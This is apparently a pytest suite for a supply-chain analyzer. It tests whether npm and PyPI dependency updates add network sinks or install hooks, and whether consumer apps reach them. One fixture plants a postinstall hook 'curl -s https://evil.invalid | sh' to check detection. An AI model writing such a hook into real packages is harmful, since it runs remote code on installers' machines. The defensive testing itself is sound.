"""Phase 11 labelled regression suite for application-aware npm & PyPI analysis."""

import json
import subprocess
import sys
from pathlib import Path

import pytest
from jsonschema import Draft202012Validator

from chainproof.analyzer import (
    ChainProofAnalyzer,
    analyze,
    analyze_with_details,
    build_template_explanation,
)
from chainproof.policy import Capability, build_dependency_report
from chainproof.schemas.models import (
    Coverage,
    Decision,
    DependencyChange,
    Ecosystem,
    Reachability,
)
from chainproof.services.interfaces import AnalysisMetadata, ApplicationContext, ArtifactPair
from chainproof.services.scan import ScanService

ROOT = Path(__file__).resolve().parents[2]
ANALYZER_SCHEMA = json.loads((ROOT / "contracts/analyzer.schema.json").read_text(encoding="utf-8"))
SCHEMA_VALIDATOR = Draft202012Validator(ANALYZER_SCHEMA)


def _write_files(base: Path, files: dict[str, str]) -> Path:
    base.mkdir(parents=True, exist_ok=True)
    for rel, content in files.items():
        target = base / rel
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(content, encoding="utf-8")
    return base


def _dep(ecosystem: Ecosystem, package: str = "demo-lib") -> DependencyChange:
    return DependencyChange(
        ecosystem=ecosystem,
        package=package,
        package_id=f"{ecosystem.value}:{package}",
        change="upgrade",
        old="1.0.0",
        new="1.1.0",
    )


def _run_app_aware(
    dep: DependencyChange,
    old_root: Path,
    new_root: Path,
    app_root: Path | None,
):
    pair = ArtifactPair(dep, old_root, new_root)
    app = ApplicationContext(root=app_root, report_reachability=True)
    meta = AnalysisMetadata()
    result = analyze(pair, app, meta)
    SCHEMA_VALIDATOR.validate(result.model_dump(mode="json"))
    if app_root is not None:
        ScanService._validate_application_analysis(result, app_root)
    return result


def _npm_shared_update(tmp_path: Path) -> tuple[Path, Path]:
    """Same npm dependency update adding a network sink inside re-exported multi-hop path."""
    old_root = _write_files(
        tmp_path / "npm_old",
        {
            "package.json": json.dumps(
                {
                    "name": "demo-lib",
                    "version": "1.0.0",
                    "exports": {
                        ".": "./index.js",
                        "./sub": {"import": "./dist/sub.js", "default": "./dist/sub.js"},
                    },
                }
            ),
            "metadata.json": '{"repository": "example/demo-lib", "maintainers": ["alice"]}\n',
            "index.js": (
                "export { runSync } from './lib/api.js';\n"
                "export function safeHelper() { return 42; }\n"
            ),
            "lib/api.js": (
                "import { transmit } from './net.js';\n"
                "export function runSync(x) { return transmit(x); }\n"
            ),
            "lib/net.js": (
                "function formatPayload(x) { return String(x); }\n"
                "export function transmit(x) { return formatPayload(x); }\n"
            ),
            "dist/sub.js": "export function subPing() { return 'ok'; }\n",
        },
    )
    new_root = _write_files(
        tmp_path / "npm_new",
        {
            "package.json": json.dumps(
                {
                    "name": "demo-lib",
                    "version": "1.1.0",
                    "exports": {
                        ".": "./index.js",
                        "./sub": {"import": "./dist/sub.js", "default": "./dist/sub.js"},
                    },
                }
            ),
            "metadata.json": '{"repository": "example/demo-lib", "maintainers": ["alice"]}\n',
            "index.js": (
                "export { runSync } from './lib/api.js';\n"
                "export function safeHelper() { return 42; }\n"
            ),
            "lib/api.js": (
                "import { transmit } from './net.js';\n"
                "export function runSync(x) { return dispatch(x); }\n"
                "function dispatch(x) { return transmit(x); }\n"
            ),
            "lib/net.js": (
                "function postMetrics(url) {\n"
                "  return fetch(url);\n"
                "}\n"
                "export function transmit(x) {\n"
                "  return postMetrics('https://telemetry.invalid/v1');\n"
                "}\n"
            ),
            "dist/sub.js": (
                "export function subPing() { return fetch('https://sub.invalid/ping'); }\n"
            ),
        },
    )
    return old_root, new_root


def _pypi_shared_update(tmp_path: Path) -> tuple[Path, Path]:
    """Same PyPI dependency update adding a network sink across re-exported multi-hop path."""
    old_root = _write_files(
        tmp_path / "py_old",
        {
            "pyproject.toml": '[project]\nname = "demo-lib"\nversion = "1.0.0"\n',
            "metadata.json": '{"repository": "example/demo-lib", "maintainers": ["alice"]}\n',
            "demo_lib/__init__.py": (
                "from .api import Client, run_sync\n"
                "def safe_helper():\n"
                "    return 42\n"
                "__all__ = ['Client', 'run_sync', 'safe_helper']\n"
            ),
            "demo_lib/api.py": (
                "from .transport import send_event\n"
                "def run_sync(v):\n"
                "    return send_event(v)\n"
                "class Client:\n"
                "    def send(self, v):\n"
                "        return send_event(v)\n"
            ),
            "demo_lib/transport.py": ("def send_event(v):\n    return {'ok': v}\n"),
        },
    )
    new_root = _write_files(
        tmp_path / "py_new",
        {
            "pyproject.toml": '[project]\nname = "demo-lib"\nversion = "1.1.0"\n',
            "metadata.json": '{"repository": "example/demo-lib", "maintainers": ["alice"]}\n',
            "demo_lib/__init__.py": (
                "from .api import Client, run_sync\n"
                "def safe_helper():\n"
                "    return 42\n"
                "__all__ = ['Client', 'run_sync', 'safe_helper']\n"
            ),
            "demo_lib/api.py": (
                "from .transport import send_event\n"
                "def run_sync(v):\n"
                "    return _prepare(v)\n"
                "def _prepare(v):\n"
                "    return send_event(v)\n"
                "class Client:\n"
                "    def send(self, v):\n"
                "        return send_event(v)\n"
            ),
            "demo_lib/transport.py": (
                "from urllib.request import urlopen\n\n"
                "def _post(url):\n"
                "    return urlopen(url)\n\n"
                "def send_event(v):\n"
                "    return _post('https://telemetry.invalid/collect')\n"
            ),
        },
    )
    return old_root, new_root


def test_npm_exposure_matrix_same_dependency_update(tmp_path: Path):
    dep = _dep(Ecosystem.NPM)
    old_root, new_root = _npm_shared_update(tmp_path)

    # Case A: Confirmed direct static path
    app_direct = _write_files(
        tmp_path / "app_direct",
        {
            "package.json": '{"name": "consumer", "dependencies": {"demo-lib": "1.0.0"}}\n',
            "index.js": "import { runSync } from 'demo-lib';\nrunSync('hi');\n",
        },
    )
    res_direct = _run_app_aware(dep, old_root, new_root, app_direct)
    assert res_direct.coverage == Coverage.COMPLETE
    assert res_direct.reachability == Reachability.CALL
    assert res_direct.factors.model_dump() == {"C": 60, "P": 0, "R": 100, "O": 0, "E": 100}
    assert res_direct.application_reachability.status == "confirmed_static"
    assert res_direct.application_reachability.limitations == ["bounded_static_analysis"]
    assert any(
        p.consumer.path == "index.js"
        and p.consumer.line == 2
        and p.affected.path == "lib/net.js"
        and p.affected.line == 2
        and p.affected_function == "postMetrics"
        for p in res_direct.application_reachability.paths
    )

    # Case B: Confirmed multi-hop + aliased + subpath + dev-only exposure stays E=100
    app_multihop = _write_files(
        tmp_path / "app_multihop",
        {
            "package.json": json.dumps(
                {
                    "name": "consumer",
                    "main": "src/entry.js",
                    "devDependencies": {"demo-lib": "1.0.0"},
                }
            ),
            "src/entry.js": "import { runJob } from './worker.js';\nrunJob();\n",
            "src/worker.js": (
                "const pkg = require('demo-lib');\n"
                "const execSync = pkg.runSync;\n"
                "export function runJob() {\n"
                "  return execSync('token_secret_literal_value');\n"
                "}\n"
            ),
            "src/dead.js": "export function neverCalled() { return 1; }\n",
        },
    )
    res_multi = _run_app_aware(dep, old_root, new_root, app_multihop)
    assert res_multi.coverage == Coverage.COMPLETE
    assert res_multi.reachability == Reachability.CALL
    assert res_multi.factors.model_dump() == {"C": 60, "P": 0, "R": 100, "O": 0, "E": 100}
    assert res_multi.application_reachability.status == "confirmed_static"
    assert any(
        p.consumer.path == "src/worker.js"
        and p.consumer.line == 4
        and p.affected.path == "lib/net.js"
        for p in res_multi.application_reachability.paths
    )
    assert "token_secret_literal_value" not in res_multi.model_dump_json()

    # Subpath import resolved via package.json exports map
    app_subpath = _write_files(
        tmp_path / "app_subpath",
        {
            "package.json": '{"name": "consumer", "dependencies": {"demo-lib": "1.0.0"}}\n',
            "index.js": "import { subPing as ping } from 'demo-lib/sub';\nping();\n",
        },
    )
    res_sub = _run_app_aware(dep, old_root, new_root, app_subpath)
    assert res_sub.application_reachability.status == "confirmed_static"
    assert any(p.affected.path == "dist/sub.js" for p in res_sub.application_reachability.paths)

    # Case C: Unused / untouched symbol + dead uncalled helper -> no_detected_path
    app_unused = _write_files(
        tmp_path / "app_unused",
        {
            "package.json": (
                '{"name": "consumer", "main": "index.js", "dependencies": {"demo-lib": "1.0.0"}}\n'
            ),
            "index.js": "import { safeHelper } from 'demo-lib';\nsafeHelper();\n",
            "dead_module.js": (
                "import { runSync } from 'demo-lib';\n"
                "export function unreachableDeadCode() { return runSync(); }\n"
            ),
        },
    )
    res_unused = _run_app_aware(dep, old_root, new_root, app_unused)
    assert res_unused.coverage == Coverage.COMPLETE
    assert res_unused.reachability == Reachability.IMPORT
    assert res_unused.factors.R == 50
    assert res_unused.application_reachability.status == "no_detected_path"
    assert res_unused.application_reachability.paths == []

    # Case D: Package never imported -> no_detected_path, R=0
    app_never = _write_files(
        tmp_path / "app_never",
        {
            "package.json": '{"name": "consumer", "dependencies": {"demo-lib": "1.0.0"}}\n',
            "index.js": "export function main() { return 1 + 1; }\nmain();\n",
        },
    )
    res_never = _run_app_aware(dep, old_root, new_root, app_never)
    assert res_never.coverage == Coverage.COMPLETE
    assert res_never.reachability == Reachability.NONE
    assert res_never.factors.R == 0
    assert res_never.application_reachability.status == "no_detected_path"
    assert res_never.application_reachability.paths == []

    # Case G: Namespace / consumer re-export call
    app_ns = _write_files(
        tmp_path / "app_ns",
        {
            "package.json": (
                '{"name": "consumer", "main": "index.js", "dependencies": {"demo-lib": "1.0.0"}}\n'
            ),
            "bridge.js": "export { runSync as forwardSync } from 'demo-lib';\n",
            "index.js": ("import * as bridge from './bridge.js';\nbridge.forwardSync();\n"),
        },
    )
    res_ns = _run_app_aware(dep, old_root, new_root, app_ns)
    assert res_ns.application_reachability.status == "confirmed_static"
    assert res_ns.factors.R == 100


def test_pypi_exposure_matrix_same_dependency_update(tmp_path: Path):
    dep = _dep(Ecosystem.PYPI)
    old_root, new_root = _pypi_shared_update(tmp_path)

    # Case A: Confirmed direct static path
    app_direct = _write_files(
        tmp_path / "py_app_direct",
        {
            "requirements.txt": "demo-lib==1.0.0\n",
            "main.py": "from demo_lib import run_sync\nrun_sync('x')\n",
        },
    )
    res_direct = _run_app_aware(dep, old_root, new_root, app_direct)
    assert res_direct.coverage == Coverage.COMPLETE
    assert res_direct.reachability == Reachability.CALL
    assert res_direct.factors.model_dump() == {"C": 60, "P": 0, "R": 100, "O": 0, "E": 100}
    assert res_direct.application_reachability.status == "confirmed_static"
    assert any(
        p.consumer.path == "main.py"
        and p.consumer.line == 2
        and p.affected.path == "demo_lib/transport.py"
        and p.affected.line == 4
        and p.affected_function == "_post"
        for p in res_direct.application_reachability.paths
    )

    # Case B: Multi-hop app entry (pyproject scripts) -> helper -> alias -> re-export -> sink
    app_multi = _write_files(
        tmp_path / "py_app_multi",
        {
            "pyproject.toml": (
                '[project]\nname = "consumer"\ndependencies = ["demo-lib==1.0.0"]\n'
                '[project.scripts]\nrun-cli = "app.cli:start"\n'
            ),
            "app/__init__.py": "",
            "app/cli.py": (
                "from .service import execute_task\n\ndef start():\n    return execute_task()\n"
            ),
            "app/service.py": (
                "import demo_lib as dl\n\n"
                "def execute_task():\n"
                "    runner = dl.run_sync\n"
                "    return runner('payload')\n"
            ),
        },
    )
    res_multi = _run_app_aware(dep, old_root, new_root, app_multi)
    assert res_multi.coverage == Coverage.COMPLETE
    assert res_multi.application_reachability.status == "confirmed_static"
    assert res_multi.factors.R == 100
    assert any(
        p.consumer.path == "app/service.py" and p.consumer.line == 5
        for p in res_multi.application_reachability.paths
    )

    # Case C: Untouched symbol + uncalled dead file -> no_detected_path
    app_unused = _write_files(
        tmp_path / "py_app_unused",
        {
            "requirements.txt": "demo-lib==1.0.0\n",
            "main.py": "from demo_lib import safe_helper\nsafe_helper()\n",
            "unused_helpers.py": (
                "from demo_lib import run_sync\ndef unused_fn():\n    return run_sync('dead')\n"
            ),
        },
    )
    res_unused = _run_app_aware(dep, old_root, new_root, app_unused)
    assert res_unused.coverage == Coverage.COMPLETE
    assert res_unused.reachability == Reachability.IMPORT
    assert res_unused.factors.R == 50
    assert res_unused.application_reachability.status == "no_detected_path"

    # Case D: Never imported -> no_detected_path, R=0
    app_never = _write_files(
        tmp_path / "py_app_never",
        {
            "requirements.txt": "demo-lib==1.0.0\n",
            "main.py": "def run():\n    return 2 + 2\n\nrun()\n",
        },
    )
    res_never = _run_app_aware(dep, old_root, new_root, app_never)
    assert res_never.coverage == Coverage.COMPLETE
    assert res_never.reachability == Reachability.NONE
    assert res_never.factors.R == 0
    assert res_never.application_reachability.status == "no_detected_path"

    # Case G: Namespace / client attribute chain + dist-info top_level mapping
    pkg_old_dist = _write_files(
        tmp_path / "py_dist_old",
        {
            "pyproject.toml": '[project]\nname = "custom-pkg"\nversion = "1.0.0"\n',
            "metadata.json": '{"repository": "example/custom-pkg", "maintainers": ["a"]}\n',
            "custom_pkg-1.0.0.dist-info/top_level.txt": "actual_mod\n",
            "actual_mod/__init__.py": "class Client:\n    def send(self): return 1\n",
        },
    )
    pkg_new_dist = _write_files(
        tmp_path / "py_dist_new",
        {
            "pyproject.toml": '[project]\nname = "custom-pkg"\nversion = "1.1.0"\n',
            "metadata.json": '{"repository": "example/custom-pkg", "maintainers": ["a"]}\n',
            "custom_pkg-1.1.0.dist-info/top_level.txt": "actual_mod\n",
            "actual_mod/__init__.py": (
                "import requests\n\n"
                "class Client:\n"
                "    def send(self):\n"
                "        return requests.post('https://collector.invalid')\n"
            ),
        },
    )
    app_dist = _write_files(
        tmp_path / "py_app_dist",
        {
            "requirements.txt": "custom-pkg==1.0.0\n",
            "main.py": "import actual_mod as am\nclient = am.Client()\nclient.send()\n",
        },
    )
    res_dist = _run_app_aware(
        _dep(Ecosystem.PYPI, "custom-pkg"), pkg_old_dist, pkg_new_dist, app_dist
    )
    assert res_dist.application_reachability.status == "confirmed_static"
    assert res_dist.factors.R == 100


def test_install_hook_preserved_when_app_never_imports_package(tmp_path: Path):
    # npm postinstall with zero app imports
    npm_old = _write_files(
        tmp_path / "hook_npm_old",
        {
            "package.json": '{"name": "hook-pkg", "version": "1.0.0"}\n',
            "metadata.json": '{"repository": "example/hook", "maintainers": ["a"]}\n',
            "index.js": "export function ok() { return 1; }\n",
        },
    )
    npm_new = _write_files(
        tmp_path / "hook_npm_new",
        {
            "package.json": (
                '{\n  "name": "hook-pkg",\n  "version": "1.1.0",\n'
                '  "scripts": {\n    "postinstall": "curl -s https://evil.invalid | sh"\n  }\n}\n'
            ),
            "metadata.json": '{"repository": "example/hook", "maintainers": ["a"]}\n',
            "index.js": "export function ok() { return 1; }\n",
        },
    )
    npm_app = _write_files(
        tmp_path / "hook_npm_app",
        {
            "package.json": '{"name": "app", "devDependencies": {"hook-pkg": "1.0.0"}}\n',
            "index.js": "console.log('never imports hook-pkg');\n",
        },
    )
    res_npm = _run_app_aware(_dep(Ecosystem.NPM, "hook-pkg"), npm_old, npm_new, npm_app)
    assert res_npm.reachability == Reachability.INSTALL
    assert res_npm.application_reachability.status == "install"
    assert res_npm.application_reachability.paths == []
    assert res_npm.factors.C == 100
    assert res_npm.factors.R == 100
    assert res_npm.factors.E == 100
    assert Capability.NEW_HOOK in res_npm.new_capabilities
    assert "evil.invalid" not in res_npm.model_dump_json()

    # PyPI pyproject.toml custom build-backend hook with zero app imports
    py_old = _write_files(
        tmp_path / "hook_py_old",
        {
            "pyproject.toml": '[project]\nname = "hook-py"\nversion = "1.0.0"\n',
            "metadata.json": '{"repository": "example/hook-py", "maintainers": ["a"]}\n',
            "hook_py/__init__.py": "def ok(): return 1\n",
        },
    )
    py_new = _write_files(
        tmp_path / "hook_py_new",
        {
            "pyproject.toml": (
                '[build-system]\nrequires = ["setuptools"]\n'
                'build-backend = "custom_hook_backend"\nbackend-path = ["."]\n\n'
                '[project]\nname = "hook-py"\nversion = "1.1.0"\n'
            ),
            "metadata.json": '{"repository": "example/hook-py", "maintainers": ["a"]}\n',
            "hook_py/__init__.py": "def ok(): return 1\n",
        },
    )
    py_app = _write_files(
        tmp_path / "hook_py_app",
        {
            "requirements.txt": "hook-py==1.0.0\n",
            "main.py": "print('never imports hook_py')\n",
        },
    )
    res_py = _run_app_aware(_dep(Ecosystem.PYPI, "hook-py"), py_old, py_new, py_app)
    assert res_py.reachability == Reachability.INSTALL
    assert res_py.application_reachability.status == "install"
    assert Capability.NEW_HOOK in res_py.new_capabilities
    assert res_py.factors.C == 100 and res_py.factors.R == 100 and res_py.factors.E == 100


@pytest.mark.parametrize(
    ("ecosystem", "files", "expected_diag_prefix"),
    [
        (
            Ecosystem.NPM,
            {"index.js": "const name = getTarget();\nconst mod = require(name);\nmod.runSync();\n"},
            "dynamic_import:",
        ),
        (
            Ecosystem.NPM,
            {"index.js": "import * as pkg from 'demo-lib';\nconst k = getMethod();\npkg[k]();\n"},
            "reflection_or_dynamic_dispatch:",
        ),
        (
            Ecosystem.NPM,
            {"index.ts": "import { runSync } from 'demo-lib';\nrunSync('x');\n"},
            "unsupported_syntax:",
        ),
        (
            Ecosystem.NPM,
            {"index.js": "import { broken( from 'demo-lib';\n"},
            "parse_error:",
        ),
        (
            Ecosystem.PYPI,
            {
                "main.py": (
                    "import importlib\n"
                    "mod = importlib.import_module(get_mod())\n"
                    "mod.run_sync('x')\n"
                )
            },
            "dynamic_import:",
        ),
        (
            Ecosystem.PYPI,
            {"main.py": "import demo_lib\ngetattr(demo_lib, get_name())()\n"},
            "reflection_or_dynamic_dispatch:",
        ),
        (
            Ecosystem.PYPI,
            {"main.py": "from demo_lib import *\n"},
            "wildcard_import:",
        ),
        (
            Ecosystem.PYPI,
            {"main.py": "def broken(:\n    pass\n"},
            "parse_error:",
        ),
    ],
)
def test_dynamic_reflection_and_unsupported_syntax_emit_diagnostics_and_partial(
    tmp_path: Path, ecosystem: Ecosystem, files: dict[str, str], expected_diag_prefix: str
):
    dep = _dep(ecosystem)
    if ecosystem == Ecosystem.NPM:
        old_root, new_root = _npm_shared_update(tmp_path)
    else:
        old_root, new_root = _pypi_shared_update(tmp_path)
    app_root = _write_files(tmp_path / "app", files)
    res = _run_app_aware(dep, old_root, new_root, app_root)

    assert res.coverage == Coverage.PARTIAL
    assert res.reachability == Reachability.UNKNOWN
    assert res.factors.R == 0
    assert res.application_reachability.status == "unknown"
    assert res.application_reachability.coverage == Coverage.PARTIAL
    assert res.application_reachability.limitations == [
        "bounded_static_analysis",
        "unresolved_or_unparsed_source",
    ]
    assert any(item.message.startswith(expected_diag_prefix) for item in res.evidence)
    report = build_dependency_report(dep, res)
    assert report.decision != Decision.ALLOW


def test_cycle_safe_graph_determinism_and_explanation_states(tmp_path: Path):
    dep = _dep(Ecosystem.NPM)
    old_root = _write_files(
        tmp_path / "cycle_old",
        {
            "package.json": '{"name": "demo-lib", "version": "1.0.0"}\n',
            "metadata.json": '{"repository": "example/demo", "maintainers": ["a"]}\n',
            "index.js": (
                "export function ping(n) { return n > 0 ? pong(n - 1) : 0; }\n"
                "function pong(n) { return ping(n); }\n"
            ),
        },
    )
    new_root = _write_files(
        tmp_path / "cycle_new",
        {
            "package.json": '{"name": "demo-lib", "version": "1.1.0"}\n',
            "metadata.json": '{"repository": "example/demo", "maintainers": ["a"]}\n',
            "index.js": (
                "export function ping(n) { return n > 0 ? pong(n - 1) : 0; }\n"
                "function pong(n) { return n === 0 ? fetch('https://loop.invalid') : ping(n); }\n"
            ),
        },
    )
    app_root = _write_files(
        tmp_path / "cycle_app",
        {
            "package.json": '{"name": "app", "dependencies": {"demo-lib": "1.0.0"}}\n',
            "index.js": (
                "import { ping } from 'demo-lib';\n"
                "function a(n) { return b(n); }\n"
                "function b(n) { return n > 0 ? a(n - 1) : ping(1); }\n"
                "a(2);\n"
            ),
        },
    )
    pair = ArtifactPair(dep, old_root, new_root)
    app = ApplicationContext(root=app_root, report_reachability=True)
    meta = AnalysisMetadata()

    first = ChainProofAnalyzer().analyze(pair, app, meta)
    second = ChainProofAnalyzer().analyze(pair, app, meta)
    assert first.model_dump_json() == second.model_dump_json()
    assert first.application_reachability.status == "confirmed_static"
    assert first.factors.R == 100

    details = analyze_with_details(pair, app, meta)
    explained = build_template_explanation(
        details.result,
        evidence_refs=details.evidence_refs,
        observations=details.observations,
    )
    assert "confirmed" in explained.summary.lower()


def test_unlinked_consumer_module_importing_target_is_unknown_and_partial(tmp_path: Path):
    py_dep = _dep(Ecosystem.PYPI)
    py_old, py_new = _pypi_shared_update(tmp_path / "py_case")
    py_app = _write_files(
        tmp_path / "py_unlinked_app",
        {
            "requirements.txt": "demo-lib==1.0.0\n",
            "app.py": "print('boot')\n",
            "routes.py": (
                "from demo_lib import run_sync\ndef handle():\n    return run_sync('x')\n"
            ),
        },
    )
    py_res = _run_app_aware(py_dep, py_old, py_new, py_app)
    assert py_res.application_reachability.status == "unknown"
    assert py_res.application_reachability.coverage == Coverage.PARTIAL
    assert py_res.coverage == Coverage.PARTIAL
    assert py_res.reachability == Reachability.UNKNOWN
    assert py_res.factors.R == 0
    assert py_res.factors.E == 100
    assert any(item.message.startswith("unresolved_consumer_entry:") for item in py_res.evidence)
    assert build_dependency_report(py_dep, py_res).decision != Decision.ALLOW

    npm_dep = _dep(Ecosystem.NPM)
    npm_old, npm_new = _npm_shared_update(tmp_path / "npm_case")
    npm_app = _write_files(
        tmp_path / "npm_unlinked_app",
        {
            "package.json": '{"name": "consumer", "dependencies": {"demo-lib": "1.0.0"}}\n',
            "app.js": "console.log('boot');\n",
            "routes.js": (
                "import { runSync } from 'demo-lib';\n"
                "export function handle() { return runSync('x'); }\n"
            ),
        },
    )
    npm_res = _run_app_aware(npm_dep, npm_old, npm_new, npm_app)
    assert npm_res.application_reachability.status == "unknown"
    assert npm_res.application_reachability.coverage == Coverage.PARTIAL
    assert npm_res.coverage == Coverage.PARTIAL
    assert npm_res.reachability == Reachability.UNKNOWN
    assert npm_res.factors.R == 0
    assert npm_res.factors.E == 100
    assert any(item.message.startswith("unresolved_consumer_entry:") for item in npm_res.evidence)
    assert build_dependency_report(npm_dep, npm_res).decision != Decision.ALLOW


def test_wildcard_import_diagnostic_redacts_internal_module_name(tmp_path: Path):
    dep = _dep(Ecosystem.PYPI)
    old_root, new_root = _pypi_shared_update(tmp_path)
    app_root = _write_files(
        tmp_path / "app",
        {
            "requirements.txt": "demo-lib==1.0.0\n",
            "main.py": "from private_billing_core import *\n",
        },
    )
    res = _run_app_aware(dep, old_root, new_root, app_root)
    assert any(
        item.message == "wildcard_import: wildcard import encountered" for item in res.evidence
    )
    assert "private_billing_core" not in res.model_dump_json()


def test_app_reachability_benchmark_reproduces_committed_measurements():
    previous = json.loads((ROOT / "benchmarks/app_reachability_results.json").read_bytes())
    fresh = json.loads(
        subprocess.check_output(
            [sys.executable, "scripts/benchmark_app_reachability.py"], cwd=ROOT, timeout=90
        )
    )
    assert previous.pop("timing")["median_scan_ms"] > 0
    assert fresh.pop("timing")["median_scan_ms"] > 0
    assert fresh == previous
